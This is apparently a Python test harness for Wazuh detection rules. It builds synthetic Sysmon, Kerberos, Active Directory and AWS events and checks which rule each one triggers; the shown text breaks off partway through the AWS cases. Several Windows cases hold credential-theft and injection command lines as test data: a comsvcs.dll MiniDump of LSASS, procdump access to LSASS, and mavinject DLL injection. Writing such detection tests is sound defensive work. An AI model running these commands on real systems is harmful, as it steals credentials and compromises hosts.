#!/usr/bin/env python3
"""Test cases for the 202000-202799 rules, the Endpoint Threats rules (203000-203399), the NemesIIS rules
(204000-204099), the Windows Sigma rules (300001-300007), the MISP rules (100620-100622), the OpenCTI rules
(100623-100625), the AbuseIPDB rule (100651), the Microsoft Defender for Endpoint rules (109000-109005, 109010-109016),
the YARA rules (200100-200103), the MikroTik RouterOS rules (204100-204118), the Sysmon config reload rules (200070,
200640, 200641), the Sysmon Event 29 rules (109212, 128101-128114), the rules for Sysmon Events 6 and 17-25
(109203-109208, 116101-116106, 117101-117106, 121101-121103, 121201), the Sysmon Event 7 exclusions (900123-900145,
900169-900186), the classic Windows PowerShell log rules (100534, 100550) and the rules that read a CDB list (100543,
102503, 200120, 200204), injected into a throwaway manager by run_tests.sh.

Every rule in these files has at least one case that must end on it, at its level; a case may also give the description
the alert must have. Near misses must not end on the rule, and controls must stay on the stock or SOCFortress rule they
ended on before. Events go through analysisd's queue socket the way the agent and the cloud modules deliver them
(inject.py, shared with Agentic AI Attacks), so they take the production decode path.

Each phase starts with a manager restart, so frequency rules count only that phase's events.

    python3 -I tests/cases.py --container NAME [--phase NAME ...] [--list]
"""
import argparse
import json
import os
import re
import subprocess
import sys
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
REPO = HERE.parent
INJECT = REPO / "Agentic AI Attacks" / "tests" / "inject.py"
PY = "/var/ossec/framework/python/bin/python3"

N = [0]


def nxt():
    N[0] += 1
    return N[0]


# ---------------------------------------------------------------------------------------------------
# Windows events (inject.py builds the agent's eventchannel message from these)
# ---------------------------------------------------------------------------------------------------

SYSMON = {"providerName": "Microsoft-Windows-Sysmon", "providerGuid": "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}",
          "version": "5", "level": "4", "opcode": "0", "keywords": "0x8000000000000000",
          "channel": "Microsoft-Windows-Sysmon/Operational"}
AUDIT_CHANNEL = {"providerName": "Microsoft-Windows-Security-Auditing", "providerGuid": "{54849625-5478-4994-a5ba-3e3b0328c30d}",
            "version": "0", "level": "0", "opcode": "0", "keywords": "0x8020000000000000", "channel": "Security"}
SCM = {"providerName": "Service Control Manager", "providerGuid": "{555908d1-a6d7-4695-8e1e-26931d2012f4}",
       "version": "0", "level": "4", "opcode": "0", "keywords": "0x8080000000000000", "channel": "System"}

SAMPLE_ACCOUNT = r"CONTOSO\alice"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
CLAUDE_DIR = r"C:\Program Files\WindowsApps\Claude_6.28899.6.0_x64__pzs8sxrjxfjjc\app"
CLAUDE = CLAUDE_DIR + r"\claude.exe"
COWORK = CLAUDE_DIR + r"\resources\cowork-svc.exe"
NODE = r"C:\Program Files\nodejs\node.exe"


def winevt(head, eid, task, eventdata, computer="ws01.contoso.local"):
    n = nxt()
    system = dict(head, eventID=str(eid), task=str(task), systemTime="2026-12-02T10:%02d:%02d.0000000Z" % (n // 60 % 60, n % 60),
                  processID="3100", threadID="4200", computer=computer, message="test event %d" % n)
    return {"kind": "winevt", "location": "EventChannel", "system": system, "eventdata": eventdata}


def guid(n):
    return "{6f11ba40-6133-6aef-4e01-%012d}" % n


def proc(image, cmdline, parent=r"C:\Windows\explorer.exe", parent_cmd=None, ofn="-", rule="-", **over):
    """Sysmon 1. over sets other fields by name (description, company, integrityLevel, user)."""
    data = {
        "ruleName": rule, "utcTime": "2026-12-02 10:00:00.000", "processGuid": guid(N[0]), "processId": "4321",
        "image": image, "fileVersion": "-", "description": "-", "product": "-", "company": "-",
        "originalFileName": ofn, "commandLine": cmdline, "currentDirectory": "C:\\Users\\alice\\", "user": SAMPLE_ACCOUNT,
        "logonGuid": "{6f11ba40-6133-6aef-e703-000000000000}", "logonId": "0x3e7", "terminalSessionId": "1",
        "integrityLevel": "Medium", "hashes": "SHA256=" + "0" * 64, "parentProcessGuid": guid(999999),
        "parentProcessId": "4100", "parentImage": parent, "parentCommandLine": parent_cmd or parent,
        "parentUser": SAMPLE_ACCOUNT}
    data.update(over)
    return winevt(SYSMON, 1, 1, data)


def remote_thread(source, target):
    return winevt(SYSMON, 8, 8, {
        "ruleName": "-", "utcTime": "2026-12-02 10:00:00.000", "sourceProcessGuid": guid(1), "sourceProcessId": "4321",
        "sourceImage": source, "targetProcessGuid": guid(2), "targetProcessId": "1234", "targetImage": target,
        "newThreadId": "777", "startAddress": "0x00007FF8A1B20000", "startModule": "-", "startFunction": "-",
        "sourceUser": SAMPLE_ACCOUNT, "targetUser": SAMPLE_ACCOUNT})


def access(source, target, mask, rule="-"):
    return winevt(SYSMON, 10, 10, {
        "ruleName": rule, "utcTime": "2026-12-02 10:00:00.000", "sourceProcessGUID": guid(1), "sourceProcessId": "4321",
        "sourceThreadId": "4400", "sourceImage": source, "targetProcessGUID": guid(2), "targetProcessId": "700",
        "targetImage": target, "grantedAccess": mask, "callTrace": r"C:\Windows\SYSTEM32\ntdll.dll+9d4c4|UNKNOWN(0)",
        "sourceUser": SAMPLE_ACCOUNT, "targetUser": r"NT AUTHORITY\SYSTEM"})


def filecreate(image, target, rule="-"):
    return winevt(SYSMON, 11, 11, {
        "ruleName": rule, "utcTime": "2026-12-02 10:00:00.000", "processGuid": guid(1), "processId": "4321",
        "image": image, "targetFilename": target, "creationUtcTime": "2026-12-02 10:00:00.000", "user": SAMPLE_ACCOUNT})


def fileexec(image, target, rule="-", user=SAMPLE_ACCOUNT, eid=29):
    """Sysmon Event 29, FileExecutableDetected (Sysmon 15.0+): an executable file written. Its fields, in order."""
    return winevt(SYSMON, eid, eid, {
        "ruleName": rule, "utcTime": "2026-12-02 10:00:00.000", "processGuid": guid(1), "processId": "4321",
        "user": user, "image": image, "targetFilename": target,
        "hashes": "SHA1=%s,MD5=%s,SHA256=%s,IMPHASH=%s" % ("1" * 40, "2" * 32, "3" * 64, "4" * 32)})


def regset(image, key, details, user=SAMPLE_ACCOUNT):
    return winevt(SYSMON, 13, 13, {
        "ruleName": "-", "eventType": "SetValue", "utcTime": "2026-12-02 10:00:00.000", "processGuid": guid(1),
        "processId": "4321", "image": image, "targetObject": key, "details": details, "user": user})


LSASS = r"C:\Windows\system32\lsass.exe"


def tgs(service, enc, ip="::ffff:10.0.5.21", user="alice@CONTOSO.LOCAL"):
    return winevt(AUDIT_CHANNEL, 4769, 14337, {
        "targetUserName": user, "targetDomainName": "CONTOSO.LOCAL", "serviceName": service,
        "serviceSid": "S-1-5-21-1-2-3-1105", "ticketOptions": "0x40810000", "ticketEncryptionType": enc,
        "ipAddress": ip, "ipPort": "50123", "status": "0x0", "logonGuid": "{00000000-0000-0000-0000-000000000000}",
        "transmittedServices": "-"}, computer="dc01.contoso.local")


def tgt(user, preauth):
    return winevt(AUDIT_CHANNEL, 4768, 14339, {
        "targetUserName": user, "targetDomainName": "CONTOSO", "targetSid": "S-1-5-21-1-2-3-1107",
        "serviceName": "krbtgt", "serviceSid": "S-1-5-21-1-2-3-502", "ticketOptions": "0x40810010", "status": "0x0",
        "ticketEncryptionType": "0x17", "preAuthType": preauth, "ipAddress": "::ffff:10.0.5.30", "ipPort": "50200",
        "certIssuerName": "", "certSerialNumber": "", "certThumbprint": ""}, computer="dc01.contoso.local")


DRS_ALL = "%%7688\r\n\t\t{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}\r\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}"


def dsaccess(subject, props=DRS_ALL):
    return winevt(AUDIT_CHANNEL, 4662, 14080, {
        "subjectUserSid": "S-1-5-21-1-2-3-1120", "subjectUserName": subject, "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x5a1c2", "objectServer": "DS", "objectType": "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}",
        "objectName": "%{6b2d4c1e-1f1a-4c3e-9d2b-1a2b3c4d5e6f}", "operationType": "Object Access",
        "handleId": "0x0", "accessList": "%%7688\r\n\t\t\t\t", "accessMask": "0x100", "properties": props,
        "additionalInfo": "-", "additionalInfo2": ""}, computer="dc01.contoso.local")


def logon(ltype, process, package):
    return winevt(AUDIT_CHANNEL, 4624, 12544, {
        "subjectUserSid": "S-1-5-21-1-2-3-1104", "subjectUserName": "alice", "subjectDomainName": "CONTOSO",
        "subjectLogonId": "0x3e7", "targetUserSid": "S-1-5-21-1-2-3-1104", "targetUserName": "alice",
        "targetDomainName": "CONTOSO", "targetLogonId": "0x8d1f2", "logonType": ltype, "logonProcessName": process,
        "authenticationPackageName": package, "workstationName": "WS01", "logonGuid": "{00000000-0000-0000-0000-000000000000}",
        "transmittedServices": "-", "lmPackageName": "-", "keyLength": "0", "processId": "0x2c4",
        "processName": r"C:\Windows\System32\svchost.exe", "ipAddress": "-", "ipPort": "-",
        "impersonationLevel": "%%1833"})


def service(name, path, account="LocalSystem"):
    return winevt(SCM, 7045, 0, {"serviceName": name, "imagePath": path, "serviceType": "user mode service",
                                 "startType": "auto start", "accountName": account})


# ---------------------------------------------------------------------------------------------------
# Cloud module events (JSON lines, as the modules send them)
# ---------------------------------------------------------------------------------------------------

def line(location, obj):
    return {"kind": "text", "location": location, "event": json.dumps(obj, separators=(",", ":"))}


def ct(name, source="iam.amazonaws.com", arn="arn:aws:iam::111122223333:user/alice", utype="IAMUser", code=None,
       request=None, response=None, extra=None):
    n = nxt()
    a = {"eventVersion": "1.08", "userIdentity": {"type": utype, "arn": arn, "accountId": "111122223333",
                                                    "principalId": "AIDAEXAMPLE%04d" % n},
         "eventTime": "2026-12-02T10:%02d:%02dZ" % (n // 60 % 60, n % 60), "eventSource": source, "eventName": name,
         "awsRegion": "us-east-1", "sourceIPAddress": "203.0.113.9", "userAgent": "aws-cli/2.17",
         "eventID": "evt-%06d" % n, "eventType": "AwsApiCall", "recipientAccountId": "111122223333",
         "source": "cloudtrail", "log_info": {"aws_account_alias": "", "log_file": "ct-%d.json.gz" % n, "s3bucket": "trail"}}
    for k, v in (("errorCode", code), ("requestParameters", request), ("responseElements", response)):
        if v is not None:
            a[k] = v
    if extra:
        a.update(extra)
        if "userIdentity" in extra:
            a["userIdentity"] = dict({"type": utype, "arn": arn, "accountId": "111122223333"}, **extra["userIdentity"])
    return line("Wazuh-AWS", {"integration": "aws", "aws": a})


def console(result, mfa="Yes", utype="IAMUser", arn="arn:aws:iam::111122223333:user/alice"):
    extra = {"additionalEventData": {"MFAUsed": mfa, "LoginTo": "https://console.aws.amazon.com/"},
             "eventType": "AwsConsoleSignIn"}
    return ct("ConsoleLogin", "signin.amazonaws.com", arn=arn, utype=utype, response={"ConsoleLogin": result},
              extra=extra)


def guardduty(severity, ftype, action="NETWORK_CONNECTION"):
    n = nxt()
    a = {"source": "guardduty", "schemaVersion": "2.0", "accountId": "111122223333", "region": "us-east-1",
         "id": "gd-%06d" % n, "type": ftype, "severity": severity, "title": "%s finding %d" % (ftype, n),
         "resource": {"resourceType": "Instance"}, "service": {"action": {"actionType": action}, "count": 1},
         "log_info": {"log_file": "gd-%d.jsonl.gz" % n, "s3bucket": "gd"}}
    return line("Wazuh-AWS", {"integration": "aws", "aws": a})


def securityhub(control, status, label, state="ACTIVE"):
    n = nxt()
    a = {"source": "securityhub", "finding": {"Id": "arn:aws:securityhub:us-east-1:111122223333:finding/%d" % n,
                                              "Title": "Control %s check %d" % (control, n),
                                              "Compliance": {"SecurityControlId": control, "Status": status},
                                              "RecordState": state, "Severity": {"Label": label},
                                              "Workflow": {"Status": "NEW"}}}
    return line("Wazuh-AWS", {"integration": "aws", "aws": a})


def gh(action, **fields):
    n = nxt()
    g = {"action": action, "actor": "alice", "org": "contoso", "repo": "contoso/payments-api",
         "@timestamp": 1796210000000 + n, "created_at": 1796210000000 + n, "_document_id": "doc-%06d" % n}
    g.update(fields)
    return line("github", {"integration": "github", "github": g})


def gcp(method, service="cloudresourcemanager.googleapis.com", resource="projects/acme-prod", severity="NOTICE",
        policy_delta=None, request=None, rtype="project", labels=None, principal="alice@acme.example"):
    n = nxt()
    p = {"@type": "type.googleapis.com/google.cloud.audit.AuditLog", "serviceName": service, "methodName": method,
         "resourceName": resource, "authenticationInfo": {"principalEmail": principal},
         "authorizationInfo": [{"resource": resource, "permission": "x.y.z", "granted": True}],
         "requestMetadata": {"callerIp": "203.0.113.20"}}
    if policy_delta is not None:
        p["serviceData"] = {"@type": "type.googleapis.com/google.iam.v1.logging.AuditData", "policyDelta": policy_delta}
    if request is not None:
        p["request"] = request
    g = {"insertId": "ins-%06d" % n, "logName": "projects/acme-prod/logs/cloudaudit.googleapis.com%2Factivity",
         "protoPayload": p, "resource": {"type": rtype, "labels": labels or {"project_id": "acme-prod"}},
         "severity": severity, "timestamp": "2026-12-02T10:00:%02dZ" % (n % 60)}
    return line("gcp-pubsub", {"integration": "gcp", "gcp": g})


def binding(action, role, member):
    return {"bindingDeltas": [{"action": action, "role": role, "member": member}]}


def scc(cls, severity, state="ACTIVE", mute="UNMUTED", category="PUBLIC_BUCKET_ACL"):
    n = nxt()
    g = {"notificationConfigName": "organizations/1/notificationConfigs/wazuh",
         "finding": {"name": "organizations/1/sources/2/findings/f%06d" % n, "category": category,
                     "findingClass": cls, "severity": severity, "state": state, "mute": mute,
                     "resourceName": "//storage.googleapis.com/acme-public", "eventTime": "2026-12-02T10:00:00Z"}}
    return line("gcp-pubsub", {"integration": "gcp", "gcp": g})


GWS_ORG = "organizations/482910337165"


def gws(service, method, etype, ename, params=(), principal="jmartinez@ridgeview.k12.example", ip="198.51.100.30",
        severity="NOTICE", log="data_access", status=None):
    """A Google Workspace audit log as gcp-pubsub delivers it (Google's Cloud Logging Workspace samples' shape)."""
    n = nxt()
    event = {"eventType": etype, "eventName": ename, "parameter": list(params)}
    if status is not None:
        event["status"] = {"success": status}
    p = {"@type": "type.googleapis.com/google.cloud.audit.AuditLog",
         "authenticationInfo": {"principalEmail": principal} if principal else {},
         "requestMetadata": {"callerIp": ip, "requestAttributes": {}, "destinationAttributes": {}},
         "serviceName": service, "methodName": method, "resourceName": GWS_ORG,
         "metadata": {"@type": "type.googleapis.com/ccc_hosted_reporting.ActivityProto",
                      "activityId": {"timeUsec": "1796378400%06d" % n, "uniqQualifier": str(5000000 + n)},
                      "event": [event]}}
    g = {"protoPayload": p, "insertId": "gws-%06d" % n,
         "resource": {"type": "audited_resource", "labels": {"service": service, "method": method}},
         "timestamp": "2026-12-02T10:00:%02dZ" % (n % 60), "severity": severity,
         "logName": "%s/logs/cloudaudit.googleapis.com%%2F%s" % (GWS_ORG, log)}
    return line("gcp-pubsub", {"integration": "gcp", "gcp": g})


def gws_p(name, value):
    if isinstance(value, bool):
        return {"type": "TYPE_BOOL", "label": "LABEL_OPTIONAL", "name": name, "boolValue": value}
    if isinstance(value, list):
        return {"type": "TYPE_STRING", "label": "LABEL_REPEATED", "name": name, "multiStrValue": value}
    return {"type": "TYPE_STRING", "label": "LABEL_OPTIONAL", "name": name, "value": value}


def gws_login(ename, method, principal="jmartinez@ridgeview.k12.example", ip="198.51.100.30", etype="login",
              params=None, status=None):
    if params is None:
        params = [gws_p("login_type", "google_password"), gws_p("login_challenge_method", ["password"])]
    return gws("login.googleapis.com", "google.login.LoginService." + method, etype, ename, params, principal, ip,
               status=status)


def gws_success(principal="jmartinez@ridgeview.k12.example", ip="198.51.100.30", suspicious=False):
    return gws_login("login_success", "loginSuccess", principal, ip, status=True,
                     params=[gws_p("login_type", "google_password"), gws_p("login_challenge_method", ["password"]),
                             gws_p("is_suspicious", suspicious)])


def gws_warning(ename, method, affected="kpatel@ridgeview.k12.example"):
    return gws_login(ename, method, None, "203.0.113.201", "account_warning",
                     [gws_p("affected_email_address", affected)], status=True)


def gws_admin(ename, method, etype, params, principal="it.tech2@ridgeview.k12.example"):
    return gws("admin.googleapis.com", "google.admin.AdminService." + method, etype, ename, params, principal,
               "203.0.113.145", log="activity")


def gws_grant(scopes, principal="s240121@students.ridgeview.k12.example", method="GetToken",
              app="Homework Helper Pro", ename="authorize"):
    return gws("oauth2.googleapis.com", "google.identity.oauth2." + method, "auth", ename,
               [gws_p("app_name", app), gws_p("client_id", "830119547723.apps.googleusercontent.com"),
                gws_p("client_type", "WEB"), gws_p("scope", scopes)], principal, "198.51.100.31", severity="INFO",
               log="activity")


def dns_servfail():
    n = nxt()
    g = {"insertId": "dns-%06d" % n, "logName": "projects/acme-prod/logs/dns.googleapis.com%2Fdns_queries",
         "jsonPayload": {"queryName": "host%d.acme.example." % n, "queryType": "A", "responseCode": "SERVFAIL",
                         "sourceIP": "10.10.0.5", "protocol": "UDP", "vmInstanceName": "web-1"},
         "resource": {"type": "dns_query", "labels": {"location": "us-central1", "project_id": "acme-prod",
                                                      "source_type": "gce-vm", "target_type": "private-zone"}},
         "severity": "INFO", "timestamp": "2026-12-02T10:00:%02dZ" % (n % 60)}
    return line("gcp-pubsub", {"integration": "gcp", "gcp": g})


def o365(operation, record_type=1, workload="Exchange", result="True", user="alice@contoso.com", **fields):
    n = nxt()
    o = {"CreationTime": "2026-12-02T10:00:%02d" % (n % 60), "Id": "00000000-0000-0000-0000-%012d" % n,
         "Operation": operation, "OrganizationId": "11111111-2222-3333-4444-555555555555", "RecordType": record_type,
         "ResultStatus": result, "UserKey": "1003200000000001", "UserType": 2, "Version": 1, "Workload": workload,
         "ClientIP": "203.0.113.30", "ObjectId": "bob@contoso.com", "UserId": user, "Subscription": "Audit.Exchange"}
    o.update(fields)
    return line("office365", {"integration": "office365", "office365": o})


def params(*pairs):
    return [{"Name": k, "Value": v} for k, v in pairs]


def modprops(*triples):
    return [{"Name": k, "NewValue": v, "OldValue": old} for k, v, old in triples]


def aad(operation, result="Success", user="admin@contoso.com", **fields):
    return o365(operation, record_type=8, workload="AzureActiveDirectory", result=result, user=user,
                Subscription="Audit.AzureActiveDirectory", **fields)


def dlp(record_type, severity, sit, meta):
    pd = [{"PolicyId": "p1", "PolicyName": "Sensitive data", "Rules": [{
        "RuleId": "r1", "RuleName": "High volume", "Severity": severity, "Actions": ["NotifyUser"],
        "ConditionsMatched": {"SensitiveInformation": [{"SensitiveInformationTypeName": sit, "Count": 3,
                                                        "Confidence": 85}]}}]}]
    workload = "Exchange" if record_type == 13 else "SharePoint"
    return o365("DlpRuleMatch", record_type=record_type, workload=workload, result="", PolicyDetails=pd,
                IncidentId="inc-%d" % N[0], Subscription="DLP.All", **meta)


def risk(event_type, level, state, rel="riskDetections", upn="alice@contoso.com"):
    n = nxt()
    m = {"resource": "identityProtection", "relationship": rel, "scan_id": n, "id": "rd-%06d" % n,
         "riskEventType": event_type, "riskLevel": level, "riskState": state, "riskDetail": "none",
         "detectionTimingType": "realtime", "activity": "signin", "ipAddress": "203.0.113.40",
         "activityDateTime": "2026-12-02T10:00:00Z", "userPrincipalName": upn, "tenant_identifier": "contoso"}
    return line("ms-graph", {"integration": "ms-graph", "ms-graph": m})


# ---------------------------------------------------------------------------------------------------
# Cases: (title, step, want, level). want is a rule ID, "not PREFIX" (must not end on a rule starting with
# PREFIX) or "none" (must not alert: level 0 or no rule).
# ---------------------------------------------------------------------------------------------------

def windows():
    return [
        ("LSASS 0x1fffff by procdump", access(r"C:\Users\alice\Downloads\procdump64.exe", LSASS, "0x1FFFFF"), "202000", 14),
        ("LSASS 0x1fffff, SOCFortress RuleName set (109101)", access(r"C:\Users\alice\Downloads\procdump64.exe", LSASS, "0x1fffff", rule="technique_id=T1003,technique_name=Credential Dumping"), "202000", 14),
        ("near miss: LSASS 0x1fffff by a product in Program Files", access(r"C:\Program Files\Vendor\agent.exe", LSASS, "0x1fffff"), "not 20200", None),
        ("near miss: LSASS 0x1fffff by Sysmon64", access(r"C:\Windows\Sysmon64.exe", LSASS, "0x1fffff"), "not 20200", None),
        ("LSASS 0x1010 by rundll32 (beats stock 92900)", access(r"C:\Windows\System32\rundll32.exe", LSASS, "0x1010"), "202001", 14),
        ("comsvcs MiniDump through rundll32", proc(r"C:\Windows\System32\rundll32.exe", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Users\Public\l.dmp full", ofn="RUNDLL32.EXE"), "202002", 14),
        ("comsvcs MiniDump, SOCFortress RuleName rundll32 (100110)", proc(r"C:\Windows\System32\rundll32.exe", r"rundll32.exe comsvcs.dll MiniDump 712 C:\temp\x.bin full", ofn="RUNDLL32.EXE", rule="technique_id=T1218.002,technique_name=rundll32.exe"), "202002", 14),
        ("comsvcs MiniDump started by WMI (stock 92069 claims at 0)", proc(r"C:\Windows\System32\rundll32.exe", r"rundll32 comsvcs.dll,#24 MiniDump 712 C:\temp\y.bin full", parent=r"C:\Windows\System32\wbem\WmiPrvSE.exe", ofn="RUNDLL32.EXE"), "202002", 14),
        ("memory dump written by procdump", filecreate(r"C:\Users\alice\Downloads\procdump64.exe", r"C:\Users\Public\lsass.dmp"), "202003", 12),
        ("near miss: memory dump written by WerFault", filecreate(r"C:\Windows\System32\WerFault.exe", r"C:\ProgramData\Microsoft\Windows\WER\Temp\app.dmp"), "not 20200", None),
        ("mavinject /INJECTRUNNING", proc(r"C:\Windows\System32\mavinject.exe", r"mavinject.exe 4120 /INJECTRUNNING C:\Users\Public\x.dll"), "202004", 12),
        ("remote thread into notepad.exe", remote_thread(r"C:\Users\alice\AppData\Local\Temp\inj.exe", r"C:\Windows\System32\notepad.exe"), "202005", 12),
        ("control: remote thread into explorer.exe stays stock 92400", remote_thread(r"C:\Users\alice\AppData\Local\Temp\inj.exe", r"C:\Windows\explorer.exe"), "92400", 12),
        ("near miss: remote thread from csrss.exe", remote_thread(r"C:\Windows\System32\csrss.exe", r"C:\Windows\explorer.exe"), "not 20200", None),
        # The SOCFortress Sysmon configuration's MSBuild RuleNames, byte for byte (100686-100688).
        ("MSBuild run from AppData, SOCFortress RuleName (100686)", proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", r"MSBuild.exe C:\Users\alice\AppData\Local\Temp\build.proj", ofn="MSBuild.exe", rule="technique_id=T1127.001,technique_name=MSBuild Executed from AppData"), "100686", 10),
        ("MSBuild with an .xml project, SOCFortress RuleName (100687)", proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", r"MSBuild.exe C:\Users\Public\task.xml", ofn="MSBuild.exe", rule="technique_id=T1127.001,technique_name=MSBuild Execution with .xml"), "100687", 10),
        ("MSBuild with a .csproj project, SOCFortress RuleName (100688)", proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe", r"MSBuild.exe C:\Users\Public\task.csproj", ofn="MSBuild.exe", rule="technique_id=T1127.001,technique_name=MSBuild Execution with .csproj"), "100688", 10),
        # 100100 (level 3, no condition) takes every Event 1 that its higher-level siblings under 61603 don't, so the
        # level-3 rules hung beside it, 100575 and 101290 among them, are never tried: a T1218 RuleName ends on 100135.
        ("control: a T1218 RuleName ends on 100100's child 100135", proc(r"C:\Windows\System32\control.exe", "control.exe", ofn="CONTROL.EXE", rule="technique_id=T1218,technique_name=Signed Binary Proxy Execution"), "100135", 3),
    ]


def active_directory():
    cases = [
        ("4769 AES ticket from IPv4 (stock 92651, level 0)", tgs("svc_sql", "0x12"), "none", None),
        ("4769 AES ticket from loopback (202100, level 0)", tgs("svc_sql", "0x12", ip="::1"), "none", None),
        ("4769 RC4 ticket for a user's service, IPv4", tgs("svc_web", "0x17", ip="::ffff:10.0.5.50"), "202101", 10),
        ("4769 RC4 ticket for a user's service, loopback", tgs("svc_web", "0x17", ip="::1"), "202101", 10),
        ("near miss: 4769 RC4 for a computer account", tgs("WS02$", "0x17"), "none", None),
        ("near miss: 4769 RC4 for krbtgt", tgs("krbtgt", "0x17", ip="::1"), "none", None),
    ]
    for i, svc in enumerate(["svc_sql", "svc_backup", "svc_web", "svc_sccm"]):
        step = tgs(svc, "0x17", ip="::ffff:10.0.5.99")
        cases.append(("Kerberoasting burst %d/4" % (i + 1), after(step) if i == 3 else step,
                      "202102" if i == 3 else "202101", 12 if i == 3 else 10))
    cases += [
        ("4768 without pre-authentication (AS-REP roasting)", tgt("legacy_app", "0"), "202103", 12),
        ("near miss: 4768 with pre-authentication", tgt("alice", "2"), "not 2021", None),
        ("4662 replication by a user (Windows Sigma 300003 takes it)", dsaccess("mallory"), "300003", 15),
        ("4662 replication by MSOL_admin (not Entra Connect's)", dsaccess("MSOL_admin"), "202104", 14),
        ("near miss: 4662 replication by a domain controller", dsaccess("DC02$"), "not 2021", None),
        ("4662 replication by Entra Connect's MSOL_ account", dsaccess("MSOL_1a2b3c4d5e6f"), "202105", 3),
        ("control: 4624 logon type 9 seclogo stays 109210", logon("9", "seclogo", "Negotiate"), "109210", 12),
    ]
    return cases


SG_OPEN = {"groupId": "sg-1", "ipPermissions": {"items": [{"ipProtocol": "tcp", "fromPort": 22, "toPort": 22,
                                                           "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}}]}}


def aws():
    a = [
        ("StopLogging", ct("StopLogging", "cloudtrail.amazonaws.com"), "202200", 13),
        ("DeleteTrail (not in Wazuh's event-name list)", ct("DeleteTrail", "cloudtrail.amazonaws.com"), "202200", 13),
        ("GuardDuty DeleteDetector", ct("DeleteDetector", "guardduty.amazonaws.com"), "202201", 13),
        ("StopConfigurationRecorder", ct("StopConfigurationRecorder", "config.amazonaws.com"), "202201", 13),
        ("root account used", ct("ListBuckets", "s3.amazonaws.com", arn="arn:aws:iam::111122223333:root", utype="Root"), "202202", 12),
        ("root: AWS service acting for it", ct("ListBuckets", "s3.amazonaws.com", arn="arn:aws:iam::111122223333:root", utype="Root", extra={"userIdentity": {"invokedBy": "support.amazonaws.com"}}), "202217", 3),
        ("root: service event", ct("ListBuckets", "s3.amazonaws.com", arn="arn:aws:iam::111122223333:root", utype="Root", extra={"eventType": "AwsServiceEvent"}), "202218", 3),
        ("console sign-in without MFA", console("Success", mfa="No"), "202203", 12),
        ("control: console sign-in with MFA stays 80253", console("Success", mfa="Yes"), "80253", 3),
        ("CreateAccessKey", ct("CreateAccessKey"), "202205", 12),
        ("CreateAccessKey refused", ct("CreateAccessKey", code="LimitExceeded"), "202216", 5),
        ("CreateAccessKey denied goes on to agentic 210101", ct("CreateAccessKey", code="AccessDenied"), "210101", 5),
        ("StopLogging denied stays 202200", ct("StopLogging", "cloudtrail.amazonaws.com", code="AccessDenied"), "202200", 13),
        ("CreateLoginProfile", ct("CreateLoginProfile"), "202206", 12),
        ("DeactivateMFADevice", ct("DeactivateMFADevice"), "202207", 12),
        ("AttachUserPolicy AdministratorAccess", ct("AttachUserPolicy", request={"userName": "bob", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}), "202208", 13),
        ("near miss: AttachUserPolicy ReadOnlyAccess", ct("AttachUserPolicy", request={"userName": "bob", "policyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}), "not 2022", None),
        ("PutRolePolicy", ct("PutRolePolicy", request={"roleName": "ci", "policyName": "inline"}), "202209", 12),
        ("security group opened to 0.0.0.0/0", ct("AuthorizeSecurityGroupIngress", "ec2.amazonaws.com", request=SG_OPEN), "202210", 12),
        ("near miss: security group opened to 10.0.0.0/8", ct("AuthorizeSecurityGroupIngress", "ec2.amazonaws.com", request={"groupId": "sg-1", "ipPermissions": {"items": [{"ipProtocol": "tcp", "fromPort": 22, "toPort": 22, "ipRanges": {"items": [{"cidrIp": "10.0.0.0/8"}]}}]}}), "not 2022", None),
        ("DeleteBucketPublicAccessBlock", ct("DeleteBucketPublicAccessBlock", "s3.amazonaws.com"), "202211", 12),
        ("PutBucketPolicy", ct("PutBucketPolicy", "s3.amazonaws.com"), "202212", 12),
        ("ScheduleKeyDeletion", ct("ScheduleKeyDeletion", "kms.amazonaws.com"), "202213", 12),
        ("GuardDuty severity 8", guardduty(8, "Backdoor:EC2/C&CActivity.B"), "202220", 13),
        ("GuardDuty severity 5.5", guardduty(5.5, "CryptoCurrency:EC2/BitcoinTool.B!DNS", "DNS_REQUEST"), "202221", 12),
        ("near miss: GuardDuty severity 5 port probe", guardduty(5, "Recon:EC2/PortProbeUnprotectedPort", "PORT_PROBE"), "not 2022", None),
        ("near miss: GuardDuty severity 2", guardduty(2, "Policy:IAMUser/RootCredentialUsage", "AWS_API_CALL"), "not 2022", None),
        ("Security Hub control failed, high", securityhub("SSM.1", "FAILED", "HIGH"), "202225", 12),
        ("Security Hub control failed, medium", securityhub("Lambda.2", "FAILED", "MEDIUM"), "202226", 7),
        ("near miss: Security Hub control passed", securityhub("Lambda.1", "PASSED", "HIGH"), "not 2022", None),
        ("near miss: Security Hub control failed, archived", securityhub("Lambda.1", "FAILED", "HIGH", state="ARCHIVED"), "not 2022", None),
        ("control: stock CloudTrail.6 rule keeps its text", securityhub("CloudTrail.6", "FAILED", "CRITICAL"), "99836", 12),
        ("control: agentic DryRun rule still fires", ct("RunInstances", "ec2.amazonaws.com", code="Client.DryRunOperation"), "210100", 4),
        ("DryRun opening a security group goes on to agentic 210100", ct("AuthorizeSecurityGroupIngress", "ec2.amazonaws.com", code="Client.DryRunOperation", request=SG_OPEN), "210100", 4),
        ("ARTEX user agent, CreateAccessKey denied, goes on to agentic 210102", ct("CreateAccessKey", code="AccessDenied", extra={"userAgent": "artex-pentest/1.4"}), "210102", 12),
        ("ARTEX user agent, CreateAccessKey: agentic 210102 over 202205", ct("CreateAccessKey", extra={"userAgent": "artex-pentest/1.4"}), "210102", 12),
        ("ARTEX user agent, PutBucketPolicy: agentic 210102 over 202212", ct("PutBucketPolicy", "s3.amazonaws.com", extra={"userAgent": "ARTEX-worker/2.0"}), "210102", 12),
